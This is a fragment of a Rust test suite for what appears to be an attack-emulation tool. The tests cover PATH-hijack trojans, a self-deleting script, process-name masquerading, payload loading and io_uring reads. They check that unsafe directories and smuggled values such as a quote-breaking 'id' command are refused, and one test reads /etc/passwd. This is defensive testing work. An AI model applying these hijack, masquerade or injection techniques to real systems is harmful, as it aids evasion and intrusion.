        fs::write(&date, format!("#!/bin/sh\ntouch {}\n", ran.display())).unwrap();
        fs::set_permissions(&date, fs::Permissions::from_mode(0o755)).unwrap();
        fs::set_permissions(&planted, fs::Permissions::from_mode(0o1777)).unwrap();
        let log = d.path().join("intercept");
        let t = ModifyEnvironmentVariable {};
        let log = ("intercept_log", log.to_str().unwrap());
        let e = t
            .execute(&config(&[("hijack_directory", planted.to_str().unwrap()), log]), false)
            .await
            .unwrap_err();
        assert!(e.contains("directory refused"), "{e}");
        assert!(!ran.exists());
        // the default is a private directory, and its trojans still run
        let r = t.execute(&config(&[log]), false).await.unwrap();
        let ls = r.artifacts.iter().find(|a| a.ends_with("/ls")).unwrap();
        assert!(ls.starts_with("/tmp/signalbench_path_hijack_"), "{ls}");
        let dir = Path::new(ls).parent().unwrap();
        assert_eq!(fs::metadata(dir).unwrap().permissions().mode() & 0o777, 0o700);
        let intercept = r.artifacts.iter().find(|a| a.contains("/intercept_")).unwrap();
        assert_eq!(fs::metadata(intercept).unwrap().permissions().mode() & 0o777, 0o600);
        assert!(fs::read_to_string(intercept).unwrap().contains("Command: ls -la /tmp"));
        t.cleanup(&r.artifacts).await.unwrap();
        assert!(!dir.exists() && !Path::new(intercept).exists());
    }

    /// rc safety S5: bash read the self-deleting script, as root, from a
    /// directory another user could have made.
    #[tokio::test]
    async fn the_self_deleting_script_needs_a_directory_of_the_runs_own() {
        use std::os::unix::fs::PermissionsExt;
        let d = tempfile::tempdir().unwrap();
        let work = d.path().join("work");
        fs::create_dir(&work).unwrap();
        let script = work.join("signalbench_self_delete_test.sh");
        fs::write(&script, "planted").unwrap();
        let log = d.path().join("log");
        let c = config(&[("work_dir", work.to_str().unwrap()), ("log_file", log.to_str().unwrap())]);
        // the script there already: refused; the directory shared: refused
        let e = SelfDeletingBinary {}.execute(&c, false).await.unwrap_err();
        assert!(e.contains("refused"), "{e}");
        assert_eq!(fs::read_to_string(&script).unwrap(), "planted");
        fs::set_permissions(&work, fs::Permissions::from_mode(0o777)).unwrap();
        let e = SelfDeletingBinary {}.execute(&c, false).await.unwrap_err();
        assert!(e.contains("directory refused"), "{e}");
        assert!(!log.exists(), "a refused run leaves nothing");
    }

    #[test]
    fn a_process_name_fits_and_cannot_leave_its_quotes() {
        assert_eq!(masquerade_name("[kworker/0:1]").unwrap(), "[kworker/0:1]");
        assert_eq!(masquerade_name("systemd-journald").unwrap(), "systemd-journal");
        assert_eq!(masquerade_name("\u{e9}\u{e9}\u{e9}\u{e9}\u{e9}\u{e9}\u{e9}\u{e9}").unwrap().len(), 14);
        for bad in ["", "a'; id; '", "a\nb"] {
            assert!(masquerade_name(bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn a_payload_another_user_could_change_is_not_loaded() {
        use std::os::unix::fs::PermissionsExt;
        assert!(loader_payload("/bin/true").is_ok());
        let d = tempfile::tempdir().unwrap();
        let p = d.path().join("p");
        fs::write(&p, "x").unwrap();
        fs::set_permissions(&p, fs::Permissions::from_mode(0o777)).unwrap();
        assert!(loader_payload(p.to_str().unwrap()).unwrap_err().contains("refused"));
        let q = d.path().join("a\"b");
        fs::write(&q, "x").unwrap();
        assert!(loader_payload(q.to_str().unwrap()).unwrap_err().contains("C string"));
    }

    /// An io_uring read of a pipe nobody writes to waited forever; so did
    /// the C2 recv on a server that never answers.
    #[test]
    fn an_iouring_operation_ends_without_an_answer() {
        use std::os::fd::AsRawFd;
        let Ok((mut ring, _)) = t1106_build_ring(32) else {
            return; // no io_uring on this kernel, or disabled
        };
        let (silent, _writer) = std::os::unix::net::UnixStream::pair().unwrap();
        let mut buf = [0u8; 5];
        let read = |ud: u64, buf: &mut [u8; 5]| {
            io_uring::opcode::Read::new(
                io_uring::types::Fd(silent.as_raw_fd()),
                buf.as_mut_ptr(),
                5,
            )
            .build()
            .user_data(ud)
        };
        // Signals meanwhile, as SIGCHLD from the run's children, neither end
        // the wait early nor change the result.
        extern "C" fn nothing(_: libc::c_int) {}
        // SAFETY: a handler that does nothing, for a signal nothing else in
        // this test process uses, sent to this very thread while it runs.
        unsafe { libc::signal(libc::SIGUSR2, nothing as extern "C" fn(libc::c_int) as libc::sighandler_t) };
        let me = unsafe { libc::pthread_self() } as usize;
        let signals = std::thread::spawn(move || {
            for _ in 0..20 {
                std::thread::sleep(Duration::from_millis(100));
                unsafe { libc::pthread_kill(me as libc::pthread_t, libc::SIGUSR2) };
            }
        });
        let started = std::time::Instant::now();
        let r = t1106_ring_submit(&mut ring, &read(0x99, &mut buf), "silent read").unwrap();
        signals.join().unwrap();
        assert!(r < 0, "{r}");
        assert!(started.elapsed() > Duration::from_secs(T1106_OP_SECS - 1), "given up on early: {:?}", started.elapsed());
        assert!(started.elapsed() < Duration::from_secs(T1106_OP_SECS + 5), "{:?}", started.elapsed());
        // the results are in the order of the entries, whatever their user_data
        (&_writer).write_all(b"hello").unwrap();
        let mut second = [0u8; 16];
        let passwd = std::fs::File::open("/etc/passwd").unwrap();
        let other = io_uring::opcode::Read::new(
            io_uring::types::Fd(passwd.as_raw_fd()),
            second.as_mut_ptr(),
            16,
        )
        .build()
        .user_data(7);
        let r = t1106_ring_submit_chain(&mut ring, &[read(7, &mut buf), other], "two").unwrap();
        assert_eq!(r, [5, 16], "{r:?}");
        assert_eq!(&buf, b"hello");
    }

    /// The lab, candidate 2: with gcc 14 T1036.003 did not compile.
    #[test]
    fn the_masquerading_binaries_compile_with_a_strict_gcc() {
        let d = tempfile::tempdir().unwrap();
        let (source, binary) = (d.path().join("k.c"), d.path().join("k"));
        fs::write(&source, masquerade_source("[kworker/0:0]")).unwrap();
        let args = masquerade_gcc(source.to_str().unwrap(), binary.to_str().unwrap());
        let gcc = crate::utils::subprocess::StdCommand::new("gcc")
            .args(args)
            .arg("-Werror=implicit-function-declaration")
            .output();
        let Ok(gcc) = gcc else {
            return; // no gcc here
        };
        assert!(gcc.status.success(), "{}", String::from_utf8_lossy(&gcc.stderr));
        assert!(binary.exists());
    }

}
